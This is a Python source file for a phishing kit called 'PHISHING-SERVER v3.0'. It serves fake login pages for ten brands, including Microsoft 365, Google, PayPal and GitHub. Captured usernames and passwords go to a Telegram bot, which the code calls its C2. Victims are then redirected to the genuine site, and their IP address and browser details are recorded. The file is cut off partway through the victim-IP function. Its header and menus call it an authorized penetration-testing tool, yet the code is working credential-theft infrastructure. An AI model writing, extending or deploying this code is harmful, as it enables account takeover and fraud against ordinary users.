#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                    PHISHING-SERVER v3.0 — ULTIMATE EDITION                 ║
║                                                                              ║
║  Authorized Penetration Testing Tool                                         ║
║  Telegram C2: Persistent Configuration                                      ║
║  Fully Isolated — One Platform At A Time                                     ║
║                                                                              ║
║  Flow:                                                                       ║
║    1. Guide to create Telegram bot                                           ║
║    2. Enter TELEGRAM_BOT_TOKEN & TELEGRAM_CHAT_ID (SAVED PERMANENTLY)       ║
║    3. Choose platform from menu                                              ║
║    4. Credentials → Telegram in REAL-TIME                                    ║
║    5. Victim redirected to legitimate site                                   ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import time
import uuid
import random
import string
import threading
import hashlib
import socket
import subprocess
import re
import webbrowser
import logging
import shutil
import platform
import argparse
import codecs
from datetime import datetime, timedelta
from collections import OrderedDict, defaultdict
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Any
from dataclasses import dataclass, asdict, field
from enum import Enum

# Fix Windows console encoding
if sys.platform == 'win32':
    sys.stdout = codecs.getwriter('utf-8')(sys.stdout.buffer, 'strict')
    sys.stderr = codecs.getwriter('utf-8')(sys.stderr.buffer, 'strict')

# Third-party imports
try:
    from flask import (
        Flask, render_template, request, redirect,
        url_for, session, jsonify, send_from_directory,
        make_response, abort, flash, Response
    )
    from dotenv import load_dotenv
    import requests as http_requests
    from user_agents import parse as ua_parse
    from colorama import init, Fore, Back, Style, just_fix_windows_console
    import pyfiglet
    from flask_cors import CORS
    from werkzeug.security import generate_password_hash, check_password_hash
    from werkzeug.middleware.proxy_fix import ProxyFix
except ImportError as e:
    print(f"[!] Missing required module: {e}")
    print("[!] Installing dependencies...")
    os.system(f"{sys.executable} -m pip install -q flask python-dotenv requests user-agents colorama pyfiglet flask-cors werkzeug")
    from flask import (
        Flask, render_template, request, redirect,
        url_for, session, jsonify, send_from_directory,
        make_response, abort, flash, Response
    )
    from dotenv import load_dotenv
    import requests as http_requests
    from user_agents import parse as ua_parse
    from colorama import init, Fore, Back, Style, just_fix_windows_console
    import pyfiglet
    from flask_cors import CORS
    from werkzeug.security import generate_password_hash, check_password_hash
    from werkzeug.middleware.proxy_fix import ProxyFix

# Initialize colorama with Windows fix
init(autoreset=True)
if sys.platform == 'win32':
    just_fix_windows_console()

# ──────────────────────────────────────────────────────────
# 📁 CONFIGURATION MANAGEMENT
# ──────────────────────────────────────────────────────────

CONFIG_FILE = ".env"
CONFIG_TEMPLATE = """# PHISHING-SERVER v3.0 Configuration
# Auto-generated on {timestamp}
# DO NOT SHARE THIS FILE

TELEGRAM_BOT_TOKEN={bot_token}
TELEGRAM_CHAT_ID={chat_id}
PORT={port}
DEBUG={debug}
CAPTURE_DIR=captured_data
LOG_LEVEL=INFO
SESSION_TIMEOUT=300
MAX_LOGIN_ATTEMPTS=5
BAN_DURATION=3600
TUNNEL_ENABLED={tunnel}
AUTO_OPEN_BROWSER={auto_browser}
"""

@dataclass
class AppConfig:
    """Application configuration"""
    telegram_bot_token: str = ""
    telegram_chat_id: str = ""
    port: int = 8080
    debug: bool = False
    capture_dir: str = "captured_data"
    log_level: str = "INFO"
    session_timeout: int = 300
    max_login_attempts: int = 5
    ban_duration: int = 3600
    tunnel_enabled: bool = True
    auto_open_browser: bool = True
    server_version: str = "3.0"
    server_name: str = "Phishing-Server"
    
    def to_dict(self) -> Dict:
        """Convert to dictionary"""
        return asdict(self)
    
    def save(self, filename: str = CONFIG_FILE) -> bool:
        """Save configuration to file"""
        try:
            content = CONFIG_TEMPLATE.format(
                timestamp=datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"),
                bot_token=self.telegram_bot_token,
                chat_id=self.telegram_chat_id,
                port=self.port,
                debug=str(self.debug).lower(),
                tunnel=str(self.tunnel_enabled).lower(),
                auto_browser=str(self.auto_open_browser).lower()
            )
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(content)
            return True
        except Exception as e:
            print(f"[!] Failed to save config: {e}")
            return False
    
    @classmethod
    def load(cls, filename: str = CONFIG_FILE) -> 'AppConfig':
        """Load configuration from file"""
        config = cls()
        
        if not os.path.exists(filename):
            return config
        
        try:
            load_dotenv(filename)
            config.telegram_bot_token = os.getenv("TELEGRAM_BOT_TOKEN", "")
            config.telegram_chat_id = os.getenv("TELEGRAM_CHAT_ID", "")
            config.port = int(os.getenv("PORT", 8080))
            config.debug = os.getenv("DEBUG", "false").lower() == "true"
            config.tunnel_enabled = os.getenv("TUNNEL_ENABLED", "true").lower() == "true"
            config.auto_open_browser = os.getenv("AUTO_OPEN_BROWSER", "true").lower() == "true"
        except Exception as e:
            print(f"[!] Failed to load config: {e}")
        
        return config

# ──────────────────────────────────────────────────────────
# 📊 DATA MODELS
# ──────────────────────────────────────────────────────────

@dataclass
class CredentialRecord:
    """Credential capture record"""
    session_id: str
    timestamp: str
    platform: str
    ip_address: str
    credentials: Dict[str, str]
    geo: Dict[str, Any] = field(default_factory=dict)
    fingerprint: Dict[str, Any] = field(default_factory=dict)
    user_agent: str = ""
    referer: str = ""
    login_attempt: int = 1
    
    def to_dict(self) -> Dict:
        """Convert to dictionary"""
        return asdict(self)
    
    def to_json(self) -> str:
        """Convert to JSON string"""
        return json.dumps(self.to_dict(), ensure_ascii=False)

# ──────────────────────────────────────────────────────────
# 🌐 PLATFORM REGISTRY — ULTIMATE EDITION
# ──────────────────────────────────────────────────────────

PLATFORMS = OrderedDict([
    ("microsoft", {
        "name": "Microsoft 365",
        "emoji": "[Email]",
        "template": "microsoft.html",
        "redirect": "https://www.office.com",
        "accent": "#0067b8",
        "logo": "microsoft.png",
        "fields": ["email", "password"],
        "field_labels": ["Email, phone, or Skype", "Password"],
        "placeholder": "someone@example.com",
        "bg_color": "#f0f2f5",
        "menu_key": "1",
        "description": "Microsoft 365 / Office 365 login"
    }),
    ("google", {
        "name": "Google",
        "emoji": "[Search]",
        "template": "google.html",
        "redirect": "https://myaccount.google.com",
        "accent": "#1a73e8",
        "logo": "google.png",
        "fields": ["email", "password"],
        "field_labels": ["Email or phone", "Password"],
        "placeholder": "your@gmail.com",
        "bg_color": "#ffffff",
        "menu_key": "2",
        "description": "Google Account login"
    }),
    ("facebook", {
        "name": "Facebook",
        "emoji": "[FB]",
        "template": "facebook.html",
        "redirect": "https://www.facebook.com",
        "accent": "#1877f2",
        "logo": "facebook.png",
        "fields": ["email", "password"],
        "field_labels": ["Email or phone number", "Password"],
        "placeholder": "Email or phone number",
        "bg_color": "#f0f2f5",
        "menu_key": "3",
        "description": "Facebook social media login"
    }),
    ("instagram", {
        "name": "Instagram",
        "emoji": "[IG]",
        "template": "instagram.html",
        "redirect": "https://www.instagram.com",
        "accent": "#0095f6",
        "logo": "instagram.png",
        "fields": ["username", "password"],
        "field_labels": ["Phone number, username, or email", "Password"],
        "placeholder": "Phone number, username, or email",
        "bg_color": "#fafafa",
        "menu_key": "4",
        "description": "Instagram social media login"
    }),
    ("linkedin", {
        "name": "LinkedIn",
        "emoji": "[Linked]",
        "template": "linkedin.html",
        "redirect": "https://www.linkedin.com",
        "accent": "#0a66c2",
        "logo": "linkedin.png",
        "fields": ["email", "password"],
        "field_labels": ["Email or phone", "Password"],
        "placeholder": "Email or phone",
        "bg_color": "#f3f2ef",
        "menu_key": "5",
        "description": "LinkedIn professional login"
    }),
    ("netflix", {
        "name": "Netflix",
        "emoji": "[Film]",
        "template": "netflix.html",
        "redirect": "https://www.netflix.com",
        "accent": "#e50914",
        "logo": "netflix.png",
        "fields": ["email", "password"],
        "field_labels": ["Email or phone number", "Password"],
        "placeholder": "Email or phone number",
        "bg_color": "#000000",
        "menu_key": "6",
        "description": "Netflix streaming login"
    }),
    ("paypal", {
        "name": "PayPal",
        "emoji": "[Money]",
        "template": "paypal.html",
        "redirect": "https://www.paypal.com",
        "accent": "#003087",
        "logo": "paypal.png",
        "fields": ["email", "password"],
        "field_labels": ["Email address", "Password"],
        "placeholder": "your@email.com",
        "bg_color": "#ffffff",
        "menu_key": "7",
        "description": "PayPal payment login"
    }),
    ("github", {
        "name": "GitHub",
        "emoji": "[Code]",
        "template": "github.html",
        "redirect": "https://github.com",
        "accent": "#2da44e",
        "logo": "github.png",
        "fields": ["login", "password"],
        "field_labels": ["Username or email address", "Password"],
        "placeholder": "username or email",
        "bg_color": "#f6f8fa",
        "menu_key": "8",
        "description": "GitHub developer login"
    }),
    ("adobe", {
        "name": "Adobe",
        "emoji": "[Design]",
        "template": "adobe.html",
        "redirect": "https://www.adobe.com",
        "accent": "#eb1000",
        "logo": "adobe.png",
        "fields": ["email", "password"],
        "field_labels": ["Email address", "Password"],
        "placeholder": "your@email.com",
        "bg_color": "#f5f5f5",
        "menu_key": "9",
        "description": "Adobe creative cloud login"
    }),
    ("outlook", {
        "name": "Outlook",
        "emoji": "[Mail]",
        "template": "outlook.html",
        "redirect": "https://outlook.live.com",
        "accent": "#0067b8",
        "logo": "outlook.png",
        "fields": ["email", "password"],
        "field_labels": ["Email, phone, or Skype", "Password"],
        "placeholder": "someone@example.com",
        "bg_color": "#f5f6f8",
        "menu_key": "10",
        "description": "Outlook / Hotmail login"
    })
])

# Map menu keys to platform keys
MENU_TO_PLATFORM = {p["menu_key"]: k for k, p in PLATFORMS.items()}

# ──────────────────────────────────────────────────────────
# 📋 LOGGING SYSTEM — FIXED ENCODING
# ──────────────────────────────────────────────────────────

class SafeLogger:
    """Safe logger with proper encoding handling"""
    
    _instance = None
    
    def __new__(cls):
        if cls._instance is None:
            cls._instance = super().__new__(cls)
            cls._instance._initialize()
        return cls._instance
    
    def _initialize(self):
        """Initialize the logger"""
        self.log_file = "logs/server.log"
        os.makedirs("logs", exist_ok=True)
        
        # Setup file logging with UTF-8
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(self.log_file, encoding='utf-8'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger("PhishingServer")
        
        # Color mapping
        self.colors = {
            "INFO": Fore.GREEN,
            "WARNING": Fore.YELLOW,
            "ERROR": Fore.RED,
            "DEBUG": Fore.CYAN,
            "SUCCESS": Fore.GREEN,
            "CRITICAL": Fore.RED + Back.WHITE
        }
    
    def _safe_print(self, msg: str):
        """Safely print a message avoiding encoding errors"""
        try:
            print(msg)
        except UnicodeEncodeError:
            # Try to encode with replacement
            try:
                print(msg.encode('ascii', errors='replace').decode('ascii'))
            except:
                # Final fallback
                print("[Message with special characters]")
    
    def _log(self, level: str, msg: str, color: bool = True):
        """Log a message with safe encoding"""
        try:
            if color and level in self.colors:
                color_code = self.colors.get(level, Fore.WHITE)
                formatted_msg = f"{color_code}[{level}]{Style.RESET_ALL} {msg}"
            else:
                formatted_msg = f"[{level}] {msg}"
            
            self._safe_print(formatted_msg)
            
            # Also write to file (handles Unicode)
            self.logger.log(
                getattr(logging, level, logging.INFO),
                msg
            )
        except Exception as e:
            # Fallback for any logging errors
            try:
                print(f"[{level}] {msg}")
            except:
                print(f"[{level}] [Message with special characters]")
    
    def info(self, msg: str):
        self._log("INFO", msg)
    
    def warning(self, msg: str):
        self._log("WARNING", msg)
    
    def error(self, msg: str):
        self._log("ERROR", msg)
    
    def debug(self, msg: str):
        self._log("DEBUG", msg)
    
    def success(self, msg: str):
        self._log("SUCCESS", msg)
    
    def critical(self, msg: str):
        self._log("CRITICAL", msg)

logger = SafeLogger()

# ──────────────────────────────────────────────────────────
# 🔧 GLOBAL STATE
# ──────────────────────────────────────────────────────────

app_config = AppConfig.load()
TELEGRAM_BOT_TOKEN = app_config.telegram_bot_token
TELEGRAM_CHAT_ID = app_config.telegram_chat_id
LOCAL_PORT = app_config.port
TUNNEL_URL = None
CURRENT_PLATFORM = None
SERVER_RUNNING = False
TUNNEL_PROCESS = None
SERVER_START_TIME = datetime.utcnow()
CAPTURE_DIR = app_config.capture_dir
SESSIONS = {}
BANNED_IPS = {}
LOGIN_ATTEMPTS = defaultdict(int)

# ──────────────────────────────────────────────────────────
# 🖥️ CLI UI FUNCTIONS — FIXED ENCODING
# ──────────────────────────────────────────────────────────

def clear_screen():
    """Clear terminal screen"""
    os.system('cls' if os.name == 'nt' else 'clear')

def safe_print(msg: str):
    """Safely print with encoding handling"""
    try:
        print(msg)
    except UnicodeEncodeError:
        try:
            print(msg.encode('ascii', errors='replace').decode('ascii'))
        except:
            print("[Message with special characters]")

def print_banner():
    """Print main banner with ASCII art"""
    clear_screen()
    try:
        # Try to generate ASCII art
        banner_text = pyfiglet.figlet_format("PHISHING", font="big")
        safe_print(f"{Fore.CYAN}{banner_text}{Style.RESET_ALL}")
    except:
        # Fallback banner
        safe_print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
        safe_print(f"{Fore.CYAN}  PHISHING-SERVER v3.0 — ULTIMATE EDITION{Style.RESET_ALL}")
        safe_print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}║         🎯 PHISHING-SERVER v3.0 — ULTIMATE EDITION     ║{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}║         🤖 Telegram C2: Persistent Configuration        ║{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}║         ⚡ Authorized Penetration Testing Only           ║{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")

def print_status_line():
    """Print Telegram connection status"""
    if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
        status = f"{Fore.GREEN}✓ CONNECTED{Style.RESET_ALL}"
        token_display = f"{TELEGRAM_BOT_TOKEN[:10]}...{TELEGRAM_BOT_TOKEN[-5:]}"
        chat_display = TELEGRAM_CHAT_ID
    elif TELEGRAM_BOT_TOKEN:
        status = f"{Fore.YELLOW}⚠ TOKEN SET{Style.RESET_ALL}"
        token_display = f"{TELEGRAM_BOT_TOKEN[:10]}...{TELEGRAM_BOT_TOKEN[-5:]}"
        chat_display = "Not set"
    else:
        status = f"{Fore.RED}✗ NOT CONFIGURED{Style.RESET_ALL}"
        token_display = "Not set"
        chat_display = "Not set"
    
    safe_print(f"  Telegram C2: {status}")
    safe_print(f"  Bot Token:   {token_display}")
    safe_print(f"  Chat ID:     {chat_display}")
    safe_print("")

def print_main_menu():
    """Print the main menu"""
    clear_screen()
    print_banner()
    print_status_line()
    
    safe_print(f"{Fore.CYAN}  ╔══════════════════════════════════════╗{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}  ║         📋 MAIN MENU                ║{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}  ╚══════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    safe_print(f"    {Fore.YELLOW}[1]{Style.RESET_ALL}  📖  Guide: Create Telegram Bot")
    safe_print(f"    {Fore.YELLOW}[2]{Style.RESET_ALL}  ⚙️   Configure Telegram (Persistent)")
    safe_print(f"    {Fore.YELLOW}[3]{Style.RESET_ALL}  🎯  Select Platform & Start")
    safe_print(f"    {Fore.YELLOW}[4]{Style.RESET_ALL}  📊  View Captured Data Stats")
    safe_print(f"    {Fore.YELLOW}[5]{Style.RESET_ALL}  🔧  Server Settings")
    safe_print(f"    {Fore.YELLOW}[6]{Style.RESET_ALL}  🌐  Tunnel Status")
    safe_print("")
    safe_print(f"    {Fore.RED}[Q]{Style.RESET_ALL}  🚪  Quit")
    safe_print("")

def print_platform_menu():
    """Print the platform selection menu"""
    clear_screen()
    print_banner()
    print_status_line()
    
    safe_print(f"{Fore.CYAN}  ╔══════════════════════════════════════╗{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}  ║   🌐 SELECT PHISHING PLATFORM       ║{Style.RESET_ALL}")
    safe_print(f"{Fore.CYAN}  ╚══════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    
    # Display in columns
    items = list(PLATFORMS.items())
    for i in range(0, len(items), 2):
        left = items[i]
        right = items[i+1] if i+1 < len(items) else None
        
        left_str = f"    {Fore.YELLOW}[{left[1]['menu_key']}]{Style.RESET_ALL}  {left[1]['emoji']}  {left[1]['name']:<15}"
        if right:
            right_str = f"    {Fore.YELLOW}[{right[1]['menu_key']}]{Style.RESET_ALL}  {right[1]['emoji']}  {right[1]['name']}"
            safe_print(f"{left_str:<40} {right_str}")
        else:
            safe_print(left_str)
    
    safe_print("")
    safe_print(f"    {Fore.RED}[Q]{Style.RESET_ALL}  🚪  Back to Main Menu")
    safe_print("")

def print_active_dashboard(platform_key: str):
    """Print the active server dashboard"""
    p = PLATFORMS[platform_key]
    clear_screen()
    
    uptime = int((datetime.utcnow() - SERVER_START_TIME).total_seconds())
    hours = uptime // 3600
    minutes = (uptime % 3600) // 60
    seconds = uptime % 60
    
    safe_print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════╗
║           🟢 SERVER ACTIVE - ISOLATED MODE             ║
╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}

{Fore.GREEN}  ┌─────────────────────────────────────────────────────┐
  │  🎯 PLATFORM:  {p['emoji']} {p['name']:<34} │
  │  🔗 ROUTE:     /{platform_key:<36} │
  │  🔄 REDIRECT:  {p['redirect'][:34]:<34} │
  │  📍 LOCAL:     http://localhost:{LOCAL_PORT:<22} │{Style.RESET_ALL}
""")
    if TUNNEL_URL:
        safe_print(f"{Fore.GREEN}  │  🌍 PUBLIC:    {TUNNEL_URL[:37]:<37} │{Style.RESET_ALL}")
    
    safe_print(f"""
{Fore.GREEN}  │  ⏱️  UPTIME:    {hours:02d}:{minutes:02d}:{seconds:02d}                      │
  └─────────────────────────────────────────────────────┘{Style.RESET_ALL}

{Fore.YELLOW}  🤖 Telegram C2: Active — ALL credentials sent here{Style.RESET_ALL}
  📊 Captured: {len([f for f in os.listdir(CAPTURE_DIR) if f.startswith('credentials_')])} sessions

{Fore.CYAN}  ─── Commands ──────────────────────────────────────────{Style.RESET_ALL}
  {Fore.YELLOW}[S]{Style.RESET_ALL}top server  |  {Fore.YELLOW}[Q]{Style.RESET_ALL}uit  |  {Fore.YELLOW}[R]{Style.RESET_ALL}efresh  |  {Fore.YELLOW}[L]{Style.RESET_ALL}og  |  {Fore.YELLOW}[H]{Style.RESET_ALL}elp
{Fore.CYAN}  ───────────────────────────────────────────────────────{Style.RESET_ALL}

  {Fore.GREEN}  ⏳ Waiting for credentials... Type 's' to stop server.{Style.RESET_ALL}
""")

def confirm_action(message: str) -> bool:
    """Ask for user confirmation"""
    try:
        resp = input(f"\n  {Fore.YELLOW}[?]{Style.RESET_ALL} {message} (Y/n): ").strip().lower()
        return resp != 'n'
    except:
        return True

def wait_for_enter():
    """Wait for Enter key"""
    try:
        input(f"\n  {Fore.YELLOW}[Press Enter to continue]{Style.RESET_ALL}")
    except:
        pass

def print_success(msg: str):
    logger.success(msg)

def print_error(msg: str):
    logger.error(msg)

def print_warning(msg: str):
    logger.warning(msg)

def print_info(msg: str):
    logger.info(msg)

# ──────────────────────────────────────────────────────────
# 📋 TELEGRAM BOT CREATION GUIDE
# ──────────────────────────────────────────────────────────

def show_telegram_bot_guide():
    """Show step-by-step guide to create a Telegram bot"""
    clear_screen()
    print_banner()
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗")
    safe_print(f"║   🤖 TELEGRAM BOT CREATION GUIDE                      ║")
    safe_print(f"╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    safe_print(f"  {Fore.YELLOW}[Step 1]{Style.RESET_ALL} Open Telegram and search for {Fore.CYAN}@BotFather{Style.RESET_ALL}")
    safe_print(f"  {Fore.YELLOW}[Step 2]{Style.RESET_ALL} Start a chat and send: {Fore.GREEN}/newbot{Style.RESET_ALL}")
    safe_print(f"  {Fore.YELLOW}[Step 3]{Style.RESET_ALL} Choose a name for your bot (e.g., 'Phishing C2 Bot')")
    safe_print(f"  {Fore.YELLOW}[Step 4]{Style.RESET_ALL} Choose a username ending in 'bot' (e.g., 'phishing_c2_bot')")
    safe_print(f"  {Fore.YELLOW}[Step 5]{Style.RESET_ALL} BotFather will reply with an HTTP API token:")
    safe_print(f"          {Fore.CYAN}1234567890:ABCdefGHIjklMNOpqrsTUVwxyz{Style.RESET_ALL}")
    safe_print("")
    safe_print(f"  {Fore.YELLOW}[Step 6]{Style.RESET_ALL} Copy that token — you'll enter it in option 2")
    safe_print("")
    safe_print(f"  {Fore.YELLOW}[Step 7]{Style.RESET_ALL} Start a chat with your new bot")
    safe_print(f"  {Fore.YELLOW}[Step 8]{Style.RESET_ALL} Send /start to your bot")
    safe_print(f"  {Fore.YELLOW}[Step 9]{Style.RESET_ALL} Come back here and select option 2 to configure")
    safe_print("")
    safe_print(f"  {Fore.GREEN}⚠️  IMPORTANT:{Style.RESET_ALL}")
    safe_print(f"  {Fore.GREEN}•{Style.RESET_ALL}  Configuration is {Fore.CYAN}SAVED PERMANENTLY{Style.RESET_ALL} in .env file")
    safe_print(f"  {Fore.GREEN}•{Style.RESET_ALL}  Your bot will receive ALL captured credentials in real time")
    safe_print(f"  {Fore.GREEN}•{Style.RESET_ALL}  Only use for authorized security testing")
    safe_print("")
    wait_for_enter()

# ──────────────────────────────────────────────────────────
# 🤖 TELEGRAM ENGINE
# ──────────────────────────────────────────────────────────

def tg_send(text: str, chat_id: str = None) -> bool:
    """Send a message to Telegram bot"""
    if not TELEGRAM_BOT_TOKEN:
        return False
    
    cid = chat_id or TELEGRAM_CHAT_ID
    if not cid:
        return False
    
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": cid,
            "text": text[:4000],
            "parse_mode": "HTML",
            "disable_web_page_preview": True
        }
        r = http_requests.post(url, data=payload, timeout=10)
        result = r.json()
        return result.get("ok", False)
    except Exception as e:
        logger.error(f"Telegram send error: {e}")
        return False

def tg_send_file(filepath: str, caption: str = "", chat_id: str = None) -> bool:
    """Send a file to Telegram bot"""
    if not TELEGRAM_BOT_TOKEN or not os.path.exists(filepath):
        return False
    
    cid = chat_id or TELEGRAM_CHAT_ID
    if not cid:
        return False
    
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": cid, "caption": caption[:1024]}
            r = http_requests.post(url, files=files, data=data, timeout=30)
        return r.json().get("ok", False)
    except Exception as e:
        logger.error(f"Telegram file error: {e}")
        return False

def test_bot_token(token: str) -> Tuple[bool, Dict]:
    """Test if a bot token is valid"""
    try:
        url = f"https://api.telegram.org/bot{token}/getMe"
        r = http_requests.get(url, timeout=10)
        data = r.json()
        if data.get("ok"):
            return True, data.get("result", {})
        else:
            return False, {"error": data.get("description", "Unknown error")}
    except Exception as e:
        return False, {"error": str(e)}

def auto_detect_chat_id() -> Optional[str]:
    """Auto-detect Chat ID from recent messages"""
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates"
        r = http_requests.get(url, params={"timeout": 5, "limit": 10}, timeout=10)
        data = r.json()
        if data.get("ok") and data.get("result"):
            for update in data["result"]:
                cid = update.get("message", {}).get("chat", {}).get("id")
                if cid:
                    return str(cid)
    except Exception as e:
        logger.error(f"Chat ID detection error: {e}")
    return None

def wait_for_chat_id() -> bool:
    """Wait for user to message the bot and capture Chat ID"""
    global TELEGRAM_CHAT_ID
    
    last_id = 0
    
    safe_print("")
    print_info("Go to Telegram and message your bot now!")
    print_info("Send anything like 'hello' or '/start'")
    print_info("Waiting for your message...")
    safe_print("")
    
    for attempt in range(60):
        try:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates"
            r = http_requests.get(
                url,
                params={"offset": last_id + 1, "timeout": 10},
                timeout=15
            )
            data = r.json()
            if data.get("ok") and data.get("result"):
                for update in data["result"]:
                    last_id = update["update_id"]
                    cid = update.get("message", {}).get("chat", {}).get("id")
                    text = update.get("message", {}).get("text", "")
                    first_name = update.get("message", {}).get("chat", {}).get("first_name", "Unknown")
                    
                    if cid:
                        TELEGRAM_CHAT_ID = str(cid)
                        safe_print("")
                        print_success(f"Chat ID detected: {cid}")
                        print_success(f"From: {first_name}")
                        print_success(f"Message: \"{text}\"")
                        
                        # Send confirmation
                        tg_send(
                            f"<b>✅ PHISHING-SERVER v3.0 CONNECTED</b>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"<b>Status:</b> Telegram C2 Active\n"
                            f"<b>Your Chat ID:</b> <code>{cid}</code>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"<i>Ready to select a platform.</i>"
                        )
                        return True
            
            sys.stdout.write(f"\r  [⏳] Waiting... ({attempt//2}s)")
            sys.stdout.flush()
            time.sleep(0.5)
            
        except Exception:
            time.sleep(0.5)
            continue
    
    safe_print("")
    print_error("Timed out waiting for Chat ID.")
    print_info("Make sure you messaged your bot on Telegram!")
    return False

# ──────────────────────────────────────────────────────────
# ⚙️ TELEGRAM CONFIGURATION (Persistent)
# ──────────────────────────────────────────────────────────

def configure_telegram():
    """Interactive Telegram configuration with persistent storage"""
    global TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID, app_config
    
    clear_screen()
    print_banner()
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗")
    safe_print(f"║   ⚙️  TELEGRAM CONFIGURATION (PERSISTENT)               ║")
    safe_print(f"╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    print_info("Configuration will be saved permanently in .env file")
    print_info("You won't need to enter these credentials again.")
    safe_print("")
    
    # Show current config
    if TELEGRAM_BOT_TOKEN:
        safe_print(f"  {Fore.CYAN}Current Token:{Style.RESET_ALL} {TELEGRAM_BOT_TOKEN[:15]}...{TELEGRAM_BOT_TOKEN[-5:]}")
    if TELEGRAM_CHAT_ID:
        safe_print(f"  {Fore.CYAN}Current Chat ID:{Style.RESET_ALL} {TELEGRAM_CHAT_ID}")
    safe_print("")
    
    if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
        if not confirm_action("Telegram already configured. Reconfigure?"):
            return False
    
    print_info("First, we need your Telegram Bot Token.")
    print_info("Get it from @BotFather — looks like: 1234567890:ABCdef...")
    safe_print("")
    
    # Step 1: Get Bot Token
    while True:
        try:
            token = input(f"  {Fore.CYAN}TELEGRAM_BOT_TOKEN > {Style.RESET_ALL}").strip()
        except:
            token = ""
        
        if not token:
            print_error("Token cannot be empty.")
            continue
        
        safe_print("")
        print_info("Testing bot token...")
        
        valid, info = test_bot_token(token)
        if valid:
            TELEGRAM_BOT_TOKEN = token
            bot_name = info.get("first_name", "Unknown")
            bot_username = info.get("username", "unknown")
            print_success(f"Bot: {bot_name} (@{bot_username})")
            break
        else:
            print_error(f"Invalid bot token: {info.get('error', 'Unknown error')}")
            print_info("Tip: Copy the EXACT token from BotFather")
            if not confirm_action("Try again?"):
                return False
    
    # Step 2: Get Chat ID
    safe_print("")
    print_info("Now we need your Chat ID.")
    print_info("I'll try to auto-detect it first...")
    
    chat_id = auto_detect_chat_id()
    if chat_id:
        TELEGRAM_CHAT_ID = chat_id
        print_success(f"Chat ID auto-detected: {TELEGRAM_CHAT_ID}")
    else:
        print_warning("Could not auto-detect. Waiting for you to message the bot...")
        print_warning("Go to Telegram, open your bot, and send any message.")
        
        if not wait_for_chat_id():
            print_error("Could not get Chat ID.")
            if confirm_action("Enter Chat ID manually?"):
                try:
                    chat_id_input = input(f"  {Fore.CYAN}TELEGRAM_CHAT_ID > {Style.RESET_ALL}").strip()
                except:
                    chat_id_input = ""
                if chat_id_input:
                    TELEGRAM_CHAT_ID = chat_id_input
                    print_success(f"Chat ID set to: {chat_id_input}")
                else:
                    return False
            else:
                return False
    
    # Step 3: Send test message
    if TELEGRAM_CHAT_ID:
        safe_print("")
        print_info("Sending test message to Telegram...")
        success = tg_send(
            f"<b>🚀 PHISHING-SERVER v3.0</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>Status:</b> Connected Successfully ✅\n"
            f"<b>Bot Token:</b> <code>{TELEGRAM_BOT_TOKEN[:15]}...{TELEGRAM_BOT_TOKEN[-5:]}</code>\n"
            f"<b>Chat ID:</b> <code>{TELEGRAM_CHAT_ID}</code>\n"
            f"<b>Time:</b> {datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S UTC')}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<i>Configuration saved permanently. Ready to select a platform.</i>"
        )
        if success:
            print_success("Test message sent to Telegram!")
        else:
            print_warning("Test message failed. Check your credentials.")
    
    # Step 4: Save configuration permanently
    app_config.telegram_bot_token = TELEGRAM_BOT_TOKEN
    app_config.telegram_chat_id = TELEGRAM_CHAT_ID
    
    if app_config.save():
        print_success("Configuration saved permanently to .env file!")
        print_info("You won't need to reconfigure on next run.")
    else:
        print_warning("Could not save configuration file.")
        print_info("You may need to reconfigure next time.")
    
    safe_print("")
    print_success("Telegram configuration complete!")
    time.sleep(1.5)
    return True

# ──────────────────────────────────────────────────────────
# 🕵️ FORENSIC COLLECTION
# ──────────────────────────────────────────────────────────

def get_client_ip() -> str:
    """Extract real client IP from request headers"""
    ip = request.headers.get('X-Forwarded-For', None)
    if ip:
        ip = ip.split(',')[0].strip()
    if not ip:
        ip = request.headers.get('CF-Connecting-IP', None)
    if not ip:
        ip = request.headers.get('X-Real-IP', None)
    if not ip:
        ip = request.headers.get('Forwarded-For', None)
    if not ip:
        ip = request.remote_addr
